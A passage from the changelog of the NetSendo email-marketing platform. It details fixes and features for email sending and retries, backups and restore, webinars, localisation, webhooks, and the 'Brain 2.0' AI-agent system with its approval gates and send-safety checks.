- **Missing `<html>`/`<body>` structure in outgoing e-mails ([#22](https://github.com/NetSendo/NetSendo/issues/22)):** messages composed in the GUI editor or sent through the API were delivered as bare HTML *fragments* — the source started straight with the preheader or a `<div>`, with no `<!DOCTYPE html>`, `<html>` or `<body>`. SpamAssassin flags this as `HTML_MIME_NO_HTML_TAG` ("HTML-only message, but there is no HTML tag", ≈ −0.6 deliverability points on Mail-Tester). A master HTML layout is now applied at the single send choke point — the new `App\Helpers\EmailHtmlDocument::wrap()` runs inside every mail provider's `send()` (SMTP, Gmail, SendGrid, NMI), so **every** outgoing message is guaranteed a valid document structure regardless of how its content was created (broadcasts, scheduled campaigns, API `POST /emails`, the "send test" action, and one-off CRM contact e-mails, which had the same defect). Content that is *already* a full document (it contains an `<html>` or `<body>` tag — hand-authored templates and the Blade-rendered system/webinar/CardIntel mailables) is detected and passed through untouched, so no message is ever double-wrapped. The wrapper emits a UTF-8 `<head>` (charset + `Content-Type` + viewport + `x-apple-disable-message-reformatting`), an `<html lang>` derived from the recipient's language / app locale, and an escaped `<title>` from the subject. Configurable via `config/netsendo.php` → `email.wrap_html_document` (env `EMAIL_WRAP_HTML_DOCUMENT`, default on) to restore the previous send-verbatim behaviour. Because the wrapper adds `<body>`/`</body>`, the existing preheader-after-`<body>` and open-pixel-before-`</body>` insertion in `SendEmailJob` now lands both inside the document body.
- **SMTP throttling / intelligent retry for transient failures ([#21](https://github.com/NetSendo/NetSendo/issues/21)):** transient SMTP responses — most notably `421 Too many connections`, but also greylisting and other temporary `4xx`/rate-limit errors — were treated as hard failures: `SendEmailJob` marked the recipient as `failed` and called `$this->fail()` immediately, so on connection-limited providers a large broadcast could leave a significant share of recipients failed and require a manual "Retry failed". Two coordinated changes fix this:
  - **Transient vs permanent classification + automatic re-queue:** new `BounceProcessingService::isTransientError()` distinguishes transient throttling/connection-limit/greylisting errors from permanent `5xx`/hard bounces. On a transient error `SendEmailJob` now **releases the job back to the queue with an exponential backoff + jitter** (`~15–30s`, then `~30–45s`) and retries up to `$tries` (3) instead of failing — the queue entry stays `queued`, not `failed`. Permanent `5xx` errors still fail immediately (and still feed inline bounce processing). The recipient is only marked failed after retries are exhausted.
  - **Staggered dispatch (no more connection bursts):** `CronScheduleService::processQueue()` previously dispatched a whole minute's allowance at once at the top of each cron tick, so the worker opened a burst of simultaneous SMTP sessions — exactly what trips the `421` limit. Sends are now spread across a configurable window (default 55s) via per-job `->delay()`, computed from the effective per-minute rate (`delay = slot × window ÷ rate`) so, e.g., 10/min goes out at ~0s, 6s, 11s, … rather than all at second 0.
  - **Configurable** via `config/netsendo.php` → `email` (all env-overridable): `transient_retry`, `transient_backoff_base`, `transient_backoff_jitter`, `stagger_sends`, `stagger_window_seconds`. The behaviour can be disabled to restore the previous immediate-fail semantics.
- **Full frontend locale parity (EN/DE/ES/PL):** closed the pre-existing translation debt in `resources/js/locales/*.json` — 864 keys missing in German, 785 in Spanish and 78 in English (vs the Polish reference) were translated and added, covering marketplace/integrations (Polar, NMI, WooCommerce), MCP server, SMS providers & lists, CRM, mailboxes (domain reputation, API keys, OAuth), system e-mails, cron, template builder, users, auth and more. 194 keys that existed only in EN/DE/ES (a legacy of content living under divergent paths, e.g. `subscribers.api_keys.*` vs the Polish reference structure) were backfilled into `pl.json`, and 9 dead object-shaped `messages.stats.add_to_list.*` keys in DE/ES — unreachable because the app reads the string key `messages.stats.add_to_list` — were replaced by the correct string form. All four locales now hold an identical set of 6675 keys (interpolation placeholders preserved; existing translations untouched; `brain.*` already at parity and left as-is).
- **Unreadable tag labels on light colors:** tag pills previously hard-coded white text over the user-chosen background color, so light tag colors (yellow, pastels, etc.) rendered the label nearly invisible. Text color is now derived automatically from the background's perceived brightness — light backgrounds get dark text, dark backgrounds keep white — via the new `useColorContrast` composable (`resources/js/Composables/useColorContrast.js`). Applied everywhere tag names are shown on their color: the Tag manager, and the Mailing List / SMS List index (cards + table), show, create, and edit screens.

### Added

- **Newer AI models in the Brain model picker + on-demand model refresh ([#28](https://github.com/NetSendo/NetSendo/issues/28)):** the NetSendo Brain → Settings → **Model AI** dropdown was missing recent models. It had two causes, both fixed.
  - **Refreshed the built-in catalog:** `AiIntegration::getDefaultModels()` was still the February 2026 list. It has been brought current (July 2026) — Anthropic now offers **Claude Opus 4.8, Sonnet 5, Haiku 4.5 and Fable 5** (older Opus/Sonnet 4.x kept as *Legacy*), xAI adds **Grok 4**, OpenAI promotes **GPT-5.2** to stable, and Google adds **Gemini 2.5 Flash-Lite** — with the per-provider defaults (`AnthropicProvider` → `claude-opus-4-8`, `GrokProvider` → `grok-4`, `OpenrouterProvider` → `openai/gpt-5.2`), the OpenRouter shortlist, the provider descriptions, and `config/ai_pricing.php` updated to match.
  - **The Brain dropdown now shows models fetched from the provider API (the "auto-fetch newest models" request):** the Brain Settings page fed its dropdown from the *static* list only, so models pulled live via the existing "fetch models" action (stored in `ai_models`) never appeared there. A new shared `AiIntegration::availableModels()` merges the current default catalog with each integration's stored/fetched models — defaults first so newly released models always show, stored rows overriding display names and appending custom/fetched extras. `BrainPageController` and `ActiveAiModelsController` now both use it (the duplicated merge logic in the latter was removed). To make the live refresh cover Claude too, **dynamic model fetching is now enabled for Anthropic** via its `GET /v1/models` endpoint (previously disabled) — so every API-based provider (OpenAI, Anthropic, xAI/Grok, OpenRouter, Gemini) can now pull its latest model list on demand, and the curated catalog above serves purely as an offline fallback.

- **Backup module — issue [#26](https://github.com/NetSendo/NetSendo/issues/26) completion (feedback, listing & restore):** the Settings → Backups screen was half-finished — clicking "Create backup" gave no indication of what was happening, freshly made backups often never appeared in the list, and there was no way to restore one. All three are now addressed.
  - **Non-blocking backups with real progress feedback (fixes "nie wiadomo co się dzieje"):** the controller previously ran `Artisan::call('backup:run')` **synchronously inside the HTTP request**. A full-application archive (`base_path()`) easily exceeds PHP-FPM's request timeout, so the page hung and the aborted run left no `.zip` behind — which is also why the created backup was "nowhere on the list". Backups now run on the queue via the new `RunBackupJob`; the request returns immediately with a "backup started" message and the page shows a live **in-progress banner** and then a **success/failure result** (with the error text on failure). Progress is tracked in a new `backup_operations` table (`BackupOperation` model) that the page polls via an Inertia partial reload, so the newly created archive appears in the list the moment it is written.
  - **Database restore (the missing feature):** a new **Restore** action per backup imports the database from the selected archive. `RestoreBackupJob` first takes an automatic **safety backup** of the current database (so the restore is reversible), then extracts the `db-dumps/*.sql` dump from the archive (`BackupManager`, handling optional `.gz` and archive encryption) and imports it with the `mysql` client — password passed via `MYSQL_PWD`, dump streamed from disk to avoid loading it into PHP memory. Because a restore can replace the `backup_operations` table itself, the job records its final status resiliently. The UI guards it behind a strong `danger` confirmation modal that spells out that **all** current data will be replaced and notes the automatic safety backup.
  - **Hardening & correctness:** fixed the `--only-db` flag being sent even for full backups (Symfony treats the mere presence of a boolean option as "set", so full backups were silently DB-only); the flag is now only passed when database-only is requested. All backup filenames are `basename()`-sanitised on download/restore/delete (path-traversal guard), missing files return a clean 404, and a second create/restore is blocked while one is already running. Native `confirm()` for delete was replaced with the shared `ConfirmModal`. New server strings live in `lang/{en,pl,de,es}/backup.php`; new UI strings were added to the `backup.*` block of all four `resources/js/locales` files. **Migration:** `2026_07_10_160000_create_backup_operations_table.php`.
- **Webinars — issue [#25](https://github.com/NetSendo/NetSendo/issues/25) build-out (finishing the module):** the remaining gaps from the "Webinary — obsługa do dokończenia" report are now implemented.
  - **Editable funnel pages (registration → thank-you → watch):** the registration, thank-you and "waiting for the broadcast" pages were fixed templates; the create/edit forms gained a **Funnel page content** section that overrides the registration headline/subheadline, the sign-up form title and button, a benefits list (one bullet per line), the thank-you headline/message, and the waiting-screen title/message. Copy is stored under `settings.content` (benefits under `settings.benefits`); every field falls back to the existing translation when left blank, so unconfigured webinars render exactly as before. Backed by the new `Webinar::pageContent()` / `benefitsList()` helpers and validated at the controller (`settings.content.*`, `settings.benefits.*`); admin labels added under `webinars.content.*` in EN/PL/DE/ES.
  - **Add-to-calendar everywhere — Google, Outlook & downloadable `.ics`:** the registration **confirmation e-mail** now carries Add-to-Calendar links (it previously had none), and the thank-you page gained an Apple/`.ics` option beside the existing Google/Outlook buttons. A new token-scoped route `GET /webinar/{slug}/calendar/{token}` (`webinar.calendar`) serves a standards-compliant iCalendar file via `WebinarRegistration::toIcs()`. The Google/Outlook accessors now return `null` — and the buttons/links are hidden — when the webinar has no start time yet, instead of linking to a dead `#`; all calendar times are emitted in UTC.
  - **Muted-autoplay with one-tap unmute for recordings:** browsers block autoplay *with sound*, which left uploaded-video and Vimeo auto-webinars on a frozen first frame. Recordings now start **muted** (so autoplay always succeeds) with a floating "tap to unmute" button that restores audio on the first click — wired through the unified `videoTracker.setMuted()` for both the native `<video>` element and the Vimeo player, and hidden automatically on the countdown/ended screens. Live YouTube is unchanged. New string `webinars.public.watch.tap_to_unmute` in all four locales.
  - **Clearer scheduling:** the start date/time field is now shown for **hybrid** webinars too (previously live-only) with a help note that it drives the countdown, and auto-webinars show an inline hint pointing to the separate Schedule screen — so a webinar is never accidentally left showing only "starting soon". (Attendee identification and per-registration attendance tracking already worked via the tokenized watch link; the confirmation e-mail already resolves a mailbox with a list-default → user-default → any-active fallback chain.)
- **Vimeo support in the Webinars module (live, auto & hybrid):** every webinar type can now use Vimeo as its video source, not just YouTube. The create/edit forms carry a video-provider selector whose options adapt to the webinar type — live offers YouTube / Vimeo, auto & hybrid offer Direct video URL / Vimeo — and only the selected provider's id is persisted (the save transform clears the others) so the player renders unambiguously from field presence. The public watch page and the host Studio preview both embed the Vimeo player (controls hidden, autoplay), and the new `Webinar::vimeoEmbedUrl()` helper handles the unlisted-video `id/hash` form.
  - **Attendance tracking parity for Vimeo recordings:** the watch page loads the Vimeo Player SDK (only when a Vimeo video is shown) behind a unified `videoTracker` abstraction, so progress/leave beacons — which drive `max_video_position_seconds`, the attended list/tags, and video-progress analytics — now work for Vimeo auto-webinars exactly as they do for the native `<video>` element. Live YouTube remains position-less, as before.
  - New nullable `webinars.vimeo_id` column (migration `2026_07_10_150000_add_vimeo_to_webinars.php`, which also backfills `video_provider = 'youtube'` for existing YouTube webinars); `video_provider` now recognises `youtube` / `vimeo` / `upload`. Translated in EN/PL/DE/ES.
- **Evergreen (schedule-synced) auto-webinar playback:** auto and hybrid webinars now resume at the correct point of the recording for late joiners instead of always starting from zero. The watch page computes the elapsed offset client-side from the session start time (accurate regardless of render/network delay) and seeks the player to it on load, then keeps the viewer locked to the schedule clock — re-syncing forward (never backward) after tab throttling or buffering, both on a periodic check and when the tab regains focus. Works identically for the native `<video>` element and the Vimeo player via the unified `videoTracker.seek()`; the controller gates it (`videoSyncEnabled`) to recording-backed auto/hybrid sessions only, so live YouTube/Vimeo streams are never seeked.
  - **End-of-recording detection:** a late joiner who arrives after the recording would already have finished (elapsed offset ≥ video length) — or a viewer who watches through to the end — now sees the "session ended" screen (with a replay link) instead of a frozen last frame or a from-zero replay. Duration is read client-side (`videoTracker.getDuration()` — native `loadedmetadata` / Vimeo `getDuration()`) with an 8 s fallback so a stalled source never blocks playback; the ended screen was extracted to a shared `webinar/partials/ended` partial reused by the server-rendered and client-revealed states.
- **Webinar replay page (native & Vimeo):** the `webinar.replay` route was previously wired to a non-existent view (500 on click); it now renders a real replay page that plays the recording from the start with full controls, for both direct-URL (`<video controls>`) and Vimeo sources, and lists the webinar's products. Replay availability (`hasReplay`) now covers Vimeo recordings and respects the `allow_replay` setting, matching the route's own guard.
- **Live tag preview:** the tag create/edit form now shows a live preview pill of the tag with its chosen color and auto-selected text color, so readability is visible before saving.

### Fixed — Brain Translations Audit

- **Frontend locale files completed:** the Vue UI reads translations from `resources/js/locales/*.json`, not the PHP lang files — all new Brain 2.0 frontend keys (guide ×75, approvals ×9, dry_run ×3, revenue KPI ×3) plus 66 PRE-EXISTING keys that were used in Monitor/Settings/Chat with Polish-only inline fallbacks (KPI cards, campaign strategy form, agent modes, suggested tasks, knowledge-base editor/bulk-delete, `edit_title`) are now present in all four locales (EN/PL/DE/ES). Full `brain.*` parity: 310 frontend keys and 290 backend keys used in code, 0 missing in any language.
- **Broken `__()` calls in Telegram commands:** `/goals`, `/report` and `/calendar` passed a default-string as the second argument of `__()` (Laravel expects a replacements array — TypeError at runtime). Fixed the calls and added the four missing keys (`goals.active_goals`, `digest.title`, `digest.recommendations`, `calendar.upcoming`) in all locales.
- **Knowledge-base bulk-delete counters:** four `t()` calls interpolated the selection count into the fallback string, so adding translations would have frozen the number — switched to vue-i18n named interpolation (`{count}`) with properly parameterized messages in all four languages.
- **PHP lang parity:** added the missing `voice.*` section (7 keys) to EN/DE/ES `brain.php` (previously PL-only).

### Added — Brain 2.0 User Guide

- **In-app Brain Guide (`/brain/guide`):** new user-facing knowledge-base page showing the full potential of the Brain system — the autonomous loop (analyze → plan → approve → execute → measure → learn), the three work modes + dry-run, all 10 agents with plain-language capability descriptions, the 4 revenue playbooks, how Brain measures money (unified ledger, click→purchase attribution, RPM, weekly P&L), how it learns from every send, the safety guarantees (pre-send pipeline, deliverability circuit breaker, permission tiers), and a 5-step quick start. Linked from the NetSendo Brain sidebar group ("Guide"); fully translated in EN/PL/DE/ES (75 keys each). New route `brain.guide` + `BrainPageController::guide`. The Settings page controllers now expose all 10 agents (previously 7) in the per-agent mode grid.

### Added — Brain 2.0 Phase 5 (Economic Allocator)

- **Attention-budget allocator ("the CFO"):** new `AllocationService` treats the weekly send budget (`max_sends_per_week`) as scarce capital. It measures RPM per campaign type through the calendar→plan→snapshot→revenue chain (calendar entries now store the executed `plan_id` in metadata for this linkage) and allocates weekly slots with Thompson-style sampling — proven earners get more sends, untested campaign types keep an optimistic exploration prior. The allocation is injected into the weekly calendar planning prompt as a data-driven directive ("newsletter: 2 sends (measured RPM 41.20 from 6 campaigns); win_back: 1 send (untested — exploration slot)").
- **Weekly P&L in the digest:** `WeeklyDigestService` gains a P&L section — period revenue from the unified ledger (total, attributed to campaigns, by source) versus estimated AI token cost (per-model from `ai_execution_logs` × `AiCostEstimator`) — surfaced in the digest payload and as a dedicated section of the AI report. The number the whole system optimizes for is now reported every week.
- **Thresholds moved to configuration:** new `config/brain.php` (hot-lead score, industry benchmark fallbacks, review windows, learning-engine and allocator parameters), all overridable per user via Brain preferences (`AiBrainSettings::getThreshold`). Replaced the hardcoded hot-lead `score >= 50` in SituationAnalyzer, AgentOrchestrator and CampaignAgent, and the hardcoded industry benchmarks in PerformanceTracker.

### Added — Brain 2.0 Phase 4 (Learning Engine)

- **Every send is an experiment:** `ai_performance_snapshots.experiment_dimensions` (new JSON column) records structured hypothesis dimensions per campaign — send day/hour, subject length/word count, emoji/question/number presence, personalization. `PerformanceLearner` now computes DETERMINISTIC per-feature win rates (avg open rate with vs without each subject feature, with lift in percentage points) instead of relying on prose lessons, and injects them into planning prompts as measured facts.
- **Deterministic best-send-time:** new `PerformanceLearner::getBestSendTime()` derives the historically best-performing hour/day from experiment dimensions; `schedule_send` snaps scheduled (non-immediate) sends to that hour — same day only, and always within the user's allowed send window. Previously best-hour insights existed only as prose in prompts; nothing actually scheduled at those times.
- **Outcome-driven goals:** `ai_goals` gains `target_metric` (`open_rate|click_rate|subscribers|revenue_30d`), `target_value`, `baseline_value`. New `GoalOutcomeService` evaluates metric goals every cron cycle: the first evaluation freezes the baseline, progress = metric movement from baseline toward target (increase and decrease targets both supported), and the goal completes ONLY when the metric reaches the target — not when sub-plans finish running. `POST /brain/api/goals` accepts `target_metric`/`target_value`. **Migration:** `2026_07_10_140000_add_learning_engine_columns.php`
- **Failure feedback loop:** plan failures are now recorded into a structured `failures` array on the goal context and read back by `decomposeGoal` — the planner sees the last 3 failed attempts ("avoid repeating these mistakes") when re-planning. Previously failures were written under per-plan keys and never read. Goal decomposition also learned about the new `funnel`/`revenue`/`deliverability` agents.

### Added — Brain 2.0 Phase 3 (Revenue Levers & Playbooks)

- **Deliverability circuit breaker:** new `DeliverabilityGuardService` wired as check #0 of the Pre-Send Safety Pipeline — Brain sends are blocked when the rolling 48h bounce rate exceeds 5%, the complaint rate exceeds 0.1% (both user-overridable via `preferences.deliverability_max_bounce_rate` / `deliverability_max_complaint_rate`), or a mailbox domain sits on a critical blacklist; critical SPF/DKIM/DMARC domain status surfaces as a warning. Sender reputation now structurally outranks any single campaign.
- **DeliverabilityAgent (read-only):** new `deliverability` Brain agent — domain auth status (SPF/DKIM/DMARC per domain), mailbox blacklist reputation, 48h bounce/complaint health with circuit-breaker state, and `spam_check_message` (SpamTriggerAnalyzer + headless inbox-placement estimate) for drafts before sending.
- **Revenue playbooks:** new `PlaybookService` with four codified funnel shapes — `welcome` (welcome→trust→first offer, list-signup trigger), `cart_abandon` (1h reminder + objection-handling offer, tag trigger), `winback` (re-engagement + comeback offer with honest sunset framing), `post_purchase` (thank-you + cross-sell/upsell). Instantiation generates every e-mail with the LLM (brand voice from the knowledge base, tone from strategy settings, user's language), creates funnel-pool messages (`status='ready'` — invisible to the broadcast cron), builds the funnel steps through `FunnelService::updateSteps` with a purchase goal step for revenue attribution, and leaves the funnel in DRAFT.
- **FunnelAgent:** new `funnel` Brain agent wiring NetSendo's most powerful automation primitive into Brain — `list_playbooks`, `create_funnel_from_playbook` (write tier), `list_funnels`, `funnel_stats` (enrollment + goal revenue), `activate_funnel` (SEND tier — funnels e-mail real people; validates via `FunnelService::validate` first, dry-run aware), `pause_funnel`. Both new agents registered in ToolRegistry, orchestrator, per-agent mode settings; translations in EN/PL/DE/ES.

### Added — Brain 2.0 Phase 2 (Revenue Layer)

- **Unified revenue ledger (`revenue_events`):** new table + `RevenueEvent` model normalizing completed payments from all platform silos — Stripe/Polar/Tpay transactions, purchase-type funnel goal conversions, WooCommerce order webhooks, and the generic purchase webhook (the last two previously persisted NO money record at all — order values were stuffed into subscriber custom fields or discarded after firing automations). Amounts stored in minor units with explicit per-event currency (provider defaults differ: Polar=USD, others=PLN). Idempotent per `(source, source_id)`. **Migration:** `2026_07_10_120000_create_revenue_events_table.php`
- **Campaign revenue attribution:** `RevenueEventService` incrementally syncs new payments each Brain cron cycle and attributes each event — funnel-goal conversions carry funnel attribution; everything else gets last-click attribution (most recent `email_clicks` row by the same subscriber within a configurable window, default 7 days, `preferences.attribution_window_days`). Subscriber backfilled by e-mail when the gateway didn't link one.
- **RevenueAgent (read-only):** new `revenue` Brain agent with `revenue_summary` (totals by currency/source, attributed share), `campaign_revenue` (top-earning campaigns with RPM — revenue per 1000 delivered), and `subscriber_ltv` (top subscribers by lifetime revenue). Registered in ToolRegistry, orchestrator, per-agent mode settings. Translations in EN/PL/DE/ES.
- **Revenue KPIs:** Monitor KPI row extended with a Revenue card (30-day total, trend vs previous 30 days, RPM, % attributed to campaigns) via `GET /brain/api/kpi`; `SituationAnalyzer` context now includes 30-day revenue totals and top-earning campaigns, so autonomous planning sees actual money signals, not just open rates.

### Added — Brain 2.0 Phase 1 (Execution Kernel)

- **Brain — ToolRegistry (single source of truth for agent actions):** new `App\Services\Brain\Tools\ToolRegistry` defining every executable step action (owning agent, permission tier, description, config shape). Agent planner prompts now generate their "Available action_types" sections from the registry (no more prompt/executor drift across 7 agents); `BaseAgent::createPlan` validates steps against the registry at plan-creation time — steps with unknown action types are rejected with a log, and a plan with zero valid steps is a planning failure; `ModeController::getActionTier` delegates to the registry. ResearchAgent filters its registry section by the user's configured research APIs.
- **Brain — Asynchronous plan execution:** new `ExecuteBrainPlanJob` (queue, 10-min timeout, no job-level retries — steps have their own retry logic). Approved plans from BOTH channels (web `POST /brain/api/plans/{id}/approve` and Telegram inline approval) are now queued instead of executed inside the HTTP request / Telegram webhook. The job logs `plan_execution_started/finished` activity events (visible in the Monitor feed) and sends the result back to Telegram when the approval came from there.
- **Brain — Approval Center in the Monitor:** new "Approvals" tab (with pending-count badge) listing all pending approvals — action plans with per-step permission-tier badges (`read`/`write`/`send`/`destructive`) and step configs, plus plan-less goal proposals. Approve/reject directly from the web UI (previously cron approvals were Telegram-only; without Telegram connected the user was never notified). New endpoints: `GET /brain/api/approvals`, `POST /brain/api/approvals/{id}/decide` (handles both plan approvals — queueing execution — and goal proposals — creating the goal). Translations in EN/PL/DE/ES.

### Added — Brain 2.0 Phase 0 (Foundation Fixes)

- **Brain — REAL campaign sending (D1):** `CampaignAgent::schedule_send` now dispatches campaigns through the actual platform pipeline (`status='scheduled'` + `scheduled_at` + `syncPlannedRecipients()` → `cron:process-queue` → `SendEmailJob`). `send_at: "immediate"` genuinely sends now (previously it silently left a draft). Audience is attached via the `contact_list_message` pivot (previously a non-existent `contact_list_id` column was set and silently dropped — Brain campaigns had NO audience). Autoresponders are protected from being flipped to broadcast. **Files:** `app/Services/Brain/Agents/CampaignAgent.php`
- **Brain — Pre-Send Safety Pipeline (D1):** new `PreSendSafetyService` enforced before every Brain send: `SpamTriggerAnalyzer` blocks on critical spam issues; `max_sends_per_week`, `max_audience_per_campaign`, `preferred_send_hours` and `excluded_days` from strategy settings are now ENFORCED in code (previously advisory-only in prompts); suppression-list recipients are skipped at queue level (the platform pipeline never consulted `SuppressionList` on send). **File:** `app/Services/Brain/PreSendSafetyService.php`
- **Brain — A/B test lifecycle (D2):** new `start_ab_test` and `apply_ab_winner` agent actions wired to `AbTestService::startTest()` / `completeTest()` — Brain-created A/B tests can now actually run and auto-send the winning variant to the remaining audience (previously tests were created as drafts and never started).
- **Brain — Permission tiers (D3):** replaced the dead `CRITICAL_ACTIONS` guard (matched against agent type, never fired) with a per-action tier map (`read`/`write`/`send`/`destructive`) in `ModeController`. Destructive actions (`clean_bounced` mass-unsubscribe, automation update/toggle/delete) ALWAYS require approval — including in autonomous cron mode. Interactive approval gate now respects per-agent modes (previously global-mode only).
- **Brain — Dry-run (simulation) mode:** new toggle in Brain Settings (`preferences.dry_run_mode`) + Monitor badge. Send/A-B actions report what they WOULD do without sending anything.
- **Brain — Full token accounting (D5):** all agent and Brain-service LLM calls now use `generateTextWithUsage` — real token counts are charged against `daily_token_limit` and logged to `ai_execution_logs` (previously agent plan/execute calls logged 0/0 and never hit the budget). New `BrainAi` tracked-call helper for services (SituationAnalyzer, GoalPlanner, CampaignCalendar, KnowledgeBase, PerformanceTracker, WeeklyDigest, intent classification). Model pricing moved from a stale hardcoded table to `config/ai_pricing.php` with 2026 model coverage (`AiCostEstimator`).

### Fixed — Brain 2.0 Phase 0

- **Silent no-op actions (D4):** unknown/unimplemented step actions now fail the step loudly instead of returning fake success ("Noted"). Removed unimplemented actions from planner prompts (`add_subscribers`, `remove_subscribers`, `segment`, `analyze_results`). Removed dead code: `handleAutonomousTasks`, `handleSemiAutoTasks`, `enrichKnowledgeBase`, `getAcceptedPriorities` in `RunBrainCronCommand`; unused `CampaignArchitectService`/`CampaignAdvisorService` dependencies in `CampaignAgent`.
- **Schema drift (D6):** added missing `ai_brain_settings.cron_max_tasks` and `ai_campaign_calendar.executed_at` columns (read/written by cron but never migrated); `ai_pending_approvals.ai_action_plan_id` is now nullable (goal proposals create plan-less approvals). **Migration:** `2026_07_10_100000_fix_brain_schema_drift.php`
- **Misleading metrics (D12):** `AnalyticsAgent` open/click rates are now computed against actually delivered emails (`message_queue_entries.status='sent'`) instead of the whole active-subscriber base; campaign comparison shows delivered counts and uses `subject` (the `name` column never existed).
- **Style-preference learning bugs:** fixed `extractStylePreferences` referencing non-existent `$plan->agent` / `$step->action` / string `result` (now `agent_type` / `action_type` / JSON-encoded result).
- **Message creation:** Brain-created messages now get correct `channel`/`type` (`email`/`broadcast`) instead of invalid `type='email'`, and no longer set the non-existent `name` column.

## [2.0.12] – Short Description

**Release date:** 2026-07-09

### Added

- **Brain — Performance-Driven Task Scoring (5th Dimension):**
  - Integrated `PerformanceLearner` signals into `TaskScorer`, adding a `performance_affinity` scoring dimension (0–25 scale) that rewards tasks matching historically successful patterns (winning days, hours, campaign types, subject patterns). Total task score range now 0–125 (previously 0–100).
  - `gatherScoringContext()` now includes `performance_signals` from `PerformanceLearner::getTuningSignals()` for data-driven prioritization.
  - **File:** `app/Services/Brain/TaskScorer.php`

- **Brain — Strategy-Aware AI Analysis & Campaign Planning:**
  - `SituationAnalyzer` now injects `PERFORMANCE INSIGHTS` (top-performing days/hours/types) and `STRATEGY CONSTRAINTS` (tone, excluded days, send limits, goal focus) into the AI analysis prompt. Added prompt instructions 9 & 10 requiring AI to respect user-defined constraints and leverage historical performance data.
  - `CampaignCalendarService` weekly planning prompt now includes `STRATEGY CONSTRAINTS` and `PERFORMANCE INSIGHTS` sections, ensuring the calendar respects excluded days, max weekly sends, preferred hours, tone, and goal focus from user settings.
  - **Files:** `app/Services/Brain/SituationAnalyzer.php`, `app/Services/Brain/CampaignCalendarService.php`

- **Brain — Calendar-Driven Autonomous Campaign Execution:**
  - New `executeDueCalendarEntries()` method in the CRON pipeline automatically picks up due `AiCampaignCalendar` entries (where `planned_date <= today` and `status = 'draft'`) and routes them through the per-agent mode pipeline. Enforces weekly send limits from user strategy settings. Safety cap of 3 entries per CRON cycle.
  - Calendar entries are converted into fully-formed tasks with campaign type, target audience, tone, and strategic context, then executed via the agent orchestrator.
  - **File:** `app/Console/Commands/RunBrainCronCommand.php`

- **Brain — Per-Agent Autonomy Mode Routing:**
  - Refactored the CRON task execution loop to route tasks based on **individual agent modes** instead of a single global work mode. Each task now checks its agent's mode via `$settings->getAgentMode($agentType)`:
    - `autonomous` → execute immediately via `AgentOrchestrator::executeCronTask()`
    - `semi_auto` → create action plan + send Telegram approval request
    - `manual` → log as suggestion, skip execution
  - This enables granular control (e.g., Campaign agent on autonomous, CRM agent on semi-auto, List agent on manual).
  - **File:** `app/Console/Commands/RunBrainCronCommand.php`

- **Brain — Strategy & Agent Mode Settings UI:**
  - **Per-Agent Mode Grid:** New `🧩 Tryby agentów` section in Brain Settings with a 7-agent grid (Campaign, List, Message, CRM, Analytics, Segmentation, Research). Each agent has an individual dropdown to select its autonomy level (Autonomous / Semi-Auto / Manual). Changes are saved independently via `PUT /brain/api/settings`.
  - **Campaign Strategy Settings:** New `🎯 Strategia kampanii` section with:
    - Communication tone selector (professional, casual, friendly, formal, humorous)
    - Max campaigns per week slider (1–20)
    - Excluded days toggle buttons (Mon–Sun)
    - Preferred send hours (from/to)
    - Goal focus selector (engagement, conversion, retention, growth)
    - Preferred topics input (comma-separated)
  - Strategy settings are persisted as a deep-merged JSON structure in `AiBrainSettings.strategy_settings`.
  - **Files:** `app/Http/Controllers/BrainController.php`, `app/Http/Controllers/BrainPageController.php`, `resources/js/Pages/Brain/Settings.vue`

- **Webhooks — per-list event picker expanded to the full subscriber lifecycle (GitHub #20):**
  - The list settings → Integration webhook event picker previously offered only the legacy short names `subscribe`, `unsubscribe`, `update`, `bounce`. It now offers the canonical event set that the webhook pipeline actually dispatches — `subscriber.created`, `subscriber.subscribed`, `subscriber.unsubscribed`, `subscriber.bounced`, `subscriber.tag_added`, `subscriber.tag_removed`. Existing lists' legacy selections are auto-mapped to the new names when the settings page loads and on save, so no configuration is lost on upgrade.
  - Added matching i18n labels for the new events in all four locales.
  - **Files:** `resources/js/Pages/MailingList/Edit.vue`, `resources/js/locales/{pl,en,de,es}.json`, `app/Models/ContactList.php`, `app/Http/Controllers/MailingListController.php`

### Changed

- **Brain — Knowledge Base Enrichment Disabled:**
  - Removed automatic knowledge base enrichment from the CRON pipeline. The Brain no longer auto-populates KB entries during autonomous execution cycles. Knowledge base management is now exclusively user-controlled via the Settings UI to prevent unwanted data accumulation.
  - **File:** `app/Console/Commands/RunBrainCronCommand.php`

### Fixed

- **Webhooks — creating a webhook failed with "Field 'secret' doesn't have a default value" (GitHub #20):**
  - The `webhooks.secret` column was `NOT NULL` with no default and was only ever populated by `Webhook::createWithSecret()`. Any other creation path (for example a plain `Webhook::create()` from Tinker) aborted with `SQLSTATE[HY000] 1364`. The `Webhook` model now auto-generates a 64-character secret on the `creating` event regardless of entry point, and a migration relaxes the column to nullable as a belt-and-suspenders guard against raw SQL inserts.
  - **Files:** `app/Models/Webhook.php`, `database/migrations/2026_07_09_000000_make_webhooks_secret_nullable.php`

- **Webhooks — the per-list webhook (list settings → Integration) never fired for real events (GitHub #20):**
  - A list's `webhook_url` was only delivered from a few inline call sites (the API list subscribe/unsubscribe endpoints, form submissions, and the "Test webhook" button), so subscriber events originating from the Web UI, unsubscribe links, bounce processing, CSV import, and tag changes were silently dropped and never appeared in `webhook_logs`. `DispatchWebhooksListener` now also delivers to the relevant list's `webhook_url` for every subscriber-lifecycle event — asynchronously via the new queued `DispatchListWebhookJob` and recorded in `webhook_logs` like registered webhooks — so per-list webhooks fire on the same real events as account-level webhooks.
  - Removed the now-redundant inline `triggerWebhook('subscribe')` call from `FormSubmissionService` (the listener covers form submissions via the `SubscriberSignedUp` event), preventing a duplicate per-list delivery. `ContactList::triggerWebhook()` — still used by the API subscribe/unsubscribe endpoints and the test button — now resolves legacy short event names to the canonical vocabulary, so lists configured either way keep matching.
  - **Files:** `app/Listeners/DispatchWebhooksListener.php`, `app/Services/WebhookDispatcher.php`, `app/Jobs/DispatchListWebhookJob.php`, `app/Models/ContactList.php`, `app/Services/Forms/FormSubmissionService.php`

- **Global unsubscribe — invalid/missing signatures now return HTTP 403 instead of 200 (GitHub #15 follow-up):**
  - Every public unsubscribe endpoint (per-list `confirm()`/`process()` and global `globalUnsubscribe()`/`globalUnsubscribeProcess()`) rendered the `unsubscribe_error` system page with a `200 OK` status when the signed-URL signature was invalid, tampered, or expired — masking failed authorization as a successful response. `renderSystemPage()` now accepts an HTTP status argument and the four signature-failure paths return `403 Forbidden`, so unauthorized access is correctly surfaced for security auditing and monitoring. The user-facing error page content is unchanged; only the status code differs.
